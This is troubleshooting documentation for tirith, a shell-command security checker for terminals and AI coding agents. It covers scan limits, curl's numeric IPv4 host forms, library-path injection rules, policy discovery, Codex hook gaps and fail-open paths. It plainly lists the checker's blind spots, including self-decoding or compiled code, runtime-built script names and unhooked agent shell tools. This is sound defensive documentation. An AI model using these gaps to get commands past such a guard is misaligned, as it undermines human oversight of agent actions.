- Encoded text is recognized by the ways that scripts usually unpack it. Code
  with its own decoder, or in a compiled program, can pass.
- A folder that you copy or clone into place is not an install command. The scan
  and the check before a script runs still apply.
- Before a run, Tirith reads the script and the local files that it loads. It
  reads the rest of the skill only when the skill is inside a folder named
  `skills`, for at most one second, 1,500 files and 20,000 folder entries, the
  skill's own scripts first and installed packages (`node_modules`, `.venv`)
  last. It asks when it could not read all of the skill's own scripts, for
  example in a folder without read permission. It asks about unread packages or
  data only when the script names a file in a package folder, or is JavaScript
  that picks the code it loads while it runs. A command that builds the script's
  name while it runs is not followed.
- Every skill that a site or repository offers is read, also when you install
  one of them, so a question can concern a skill you did not name.

## Long scripts and analysis limits

tirith analyzes a checked command completely up to fixed limits: 1 MiB of shell
text, 16384 shell words, 4096 commands, 96 KiB or 4096 words per simple
command, and 256 nested bodies (substitutions, groups, wrapper, function and
shell-fed heredoc bodies) totalling 256 KiB per level. An agent's batch script
of a few hundred to a few thousand lines and a heredoc file write of several
thousand lines fit. Past a limit, the unexamined part is blocked as
`analysis_incomplete` ("Command exceeds Tirith's analysis size limits" or
"Command analysis exceeded its work budget") instead of being treated as clean,
so a destructive command cannot hide after it. Split such a script into several
checked commands.

## Numeric curl destinations and ports

`curl HOST PORT` supplies two URL operands. For example, curl interprets the
second operand in `curl -sv 203.0.113.10 8080` as the numeric IPv4 host
`0.0.31.144`. A destination port belongs in the URL:
`curl -sv http://203.0.113.10:8080/`.

Curl also accepts decimal, hexadecimal, octal and shortened dotted IPv4 hosts.
Tirith preserves those destinations in analysis and shows both the original host
and its canonical address when they differ. Values consumed by options such as
`--local-port 8080` or `--output 8080` are not additional destinations. Netcat's
separate `HOST PORT` grammar is different.

For example, `curl -sv 134744072` names `8.8.8.8` (#255). Since 0.5.3 the
checker distinguishes numeric option values such as `git clone --depth 1`
and `wget -t 3` from destinations. A later URL or a URL-valued option such
as `wget --base` is still checked.

See curl's [URL operand rules](https://curl.se/docs/manpage.html#URL) and
[numeric address syntax](https://curl.se/docs/url-syntax.html#numerical-ipv4-addresses).

## Clearing a library search path

Since 0.5.3, in the POSIX checker, `export LD_LIBRARY_PATH=`,
`env LD_LIBRARY_PATH='' printf ok` and `LD_LIBRARY_PATH="" printf ok` set
a provably empty value (#302). These alone do not trigger
`code_injection_env`. `:` contains empty search components, not an empty
value. Quoted whitespace and expansions such as `"$LIBS"` are not literal
clears either. Tirith does not run a substitution to find out what it
returns. Other assignments, including `LD_PRELOAD`, are checked separately.

## False positives

If a command is incorrectly blocked or warned:
1. Run `tirith why` to see which rule triggered
2. Add the URL to your allowlist: `~/.config/tirith/allowlist`
3. Override the rule severity in policy.yaml: `severity_overrides: { rule_id: LOW }`

## Policy discovery

tirith searches for policy in this order:
1. `TIRITH_POLICY_ROOT` env var → `$TIRITH_POLICY_ROOT/.tirith/policy.yaml` (or `.yml`)
2. Walk up from CWD looking for `.tirith/policy.yaml` (or `.yml`)
3. `~/.config/tirith/policy.yaml` (or `.yml`) (user-level)

Use `tirith doctor` to see which policy files are active.

## Warp terminal: silent blocking

Warp terminal handles `/dev/tty` output differently than traditional terminals. The bash, zsh and fish hooks write block/warn messages to stderr by default, with no Warp-specific detection. They write to `/dev/tty` only when `TIRITH_OUTPUT=tty` is set, so if block/warn messages aren't showing, make sure that override is not in effect:

```bash
# Add to your ~/.zshrc or ~/.bashrc
unset TIRITH_OUTPUT
```

`tty` is the only value the hooks recognize; any other value, or none, keeps the stderr default, which Warp displays correctly.

## Codex: MCP works, but direct shell commands still run

`tirith setup codex` puts Tirith's cooperative MCP tools behind a gateway.
It does not install a native Codex `PreToolUse` hook. An explicit check can
return Block while the agent's own shell tool still runs the command.

- **Terminal:** `tirith doctor --verify-shell` tests only that interactive
  shell. Launching Codex from it does not transfer the hook to child tools.
- **Native tool:** identify the actual launcher. `--install-zshenv` helps
  only when zsh reads the managed `.zshenv` and checks its command string.
  A profile-free `bash --noprofile --norc -c` with `BASH_ENV` unset does
  neither. The `tirith agent codex-pre-tool-use` adapter (since 0.5.3) requires
  a separate, trusted, synchronous Bash hook (#288). It changes no settings.
  Verify that managed policy allows the hook and the matcher covers this tool.
  It always checks [offline](#offline-checks-and-incomplete-package-lookups):
  it cannot fetch a new server rule, and `policy_fetch_fail_mode: closed`
  refuses even with a reachable, fully configured legacy policy server.
- **Routed MCP:** check `codex mcp get tirith-gateway` in the intended
  workspace. Use the registered `--config` path, not an assumed `gateway.yaml`.
  Other servers need their own gateway route and matching command fields.
  Gateway startup requires valid local policy, not a successful legacy
  server fetch. A running gateway does not prove the native hook ran.

An ordinary warning defers by default. The adapter sends a JSON
`systemMessage` on stdout and a notice on stderr, not a permission decision.
Whether your host displays the notice is a separate question.

Separate **adapter errors** from **host failures**. Tirith denies malformed
input and checker timeouts by default. `TIRITH_FAIL_OPEN=1` defers on errors
without a verdict; it cannot reverse a known refusal. In the
[Codex CLI 0.177.4 trial](../mcp/clients/codex.md#native-host-trial), the
host ran the tool by default when the handler executable was missing, its
output was malformed or the host timed out. Explicit `"onFailure": "block"`
stopped those attempts. It cannot cover an absent or skipped hook or turn a
successful deferral into a denial.

Follow the [Codex verification steps](../mcp/clients/codex.md#verify-each-path-separately)
with the harmless print control and local pipe probe. Require a successful
control, a refusal from the intended layer and no execution output or
upstream delivery for the probe. A local smoke pass is not a Codex result.

## Unexpected tirith exit codes

Tirith uses a **mixed fail-safe policy** for unexpected exit codes (crashes, OOM-kills, missing binary). The policy balances safety against terminal usability:

- **Bash enter mode**: Auto-degrades to preexec on unexpected tirith exit code. The current command is not executed; subsequent commands go through preexec warn-only mode. Recoverable via `tirith doctor --reset-bash-safe-mode` or `export TIRITH_BASH_MODE=enter`.
- **Zsh / Fish, negotiated receipt protocol v3**: An unexpected exit code or
  malformed response blocks the current command. Receipt capture, cleanup, or
  durable-commit failures also block, and unresolved evidence is never promoted
  to confirmed execution.
- **Zsh / Fish, legacy protocol-off fallback**: Warns and executes on an
  unexpected preflight exit code to preserve the historical terminal behavior.
  Expected legacy results still honor allow, block, warn, and warn-ack flows.
- **PowerShell (handler since 0.5.3)**: An unknown preflight exit code with
  no approval metadata still warns and runs unprotected. A missing checker,
  temporary storage failure or invalid required metadata instead stops the
  command. Restore the executable or storage and retry. An explicit block or
  deferred block is never permission.
- **All paste paths**: Fail-closed — discards paste on any unexpected exit code. Safe because you can re-paste.

Negotiated protocol v3 expects `0` (allow), `1` (block), or `2` (warn), plus
the exact receipt framing documented in `docs/shell-hook-conformance.md`.
The legacy Bash/Zsh/Fish approval flow additionally expects `3` (warn with
explicit acknowledgement). Anything else is treated as unexpected under the
mode-specific policy above.

## Audit log location

Default: `~/.local/share/tirith/log.jsonl` (XDG-compliant)

Each entry is a JSON line with timestamp, action, rule IDs, and redacted command.
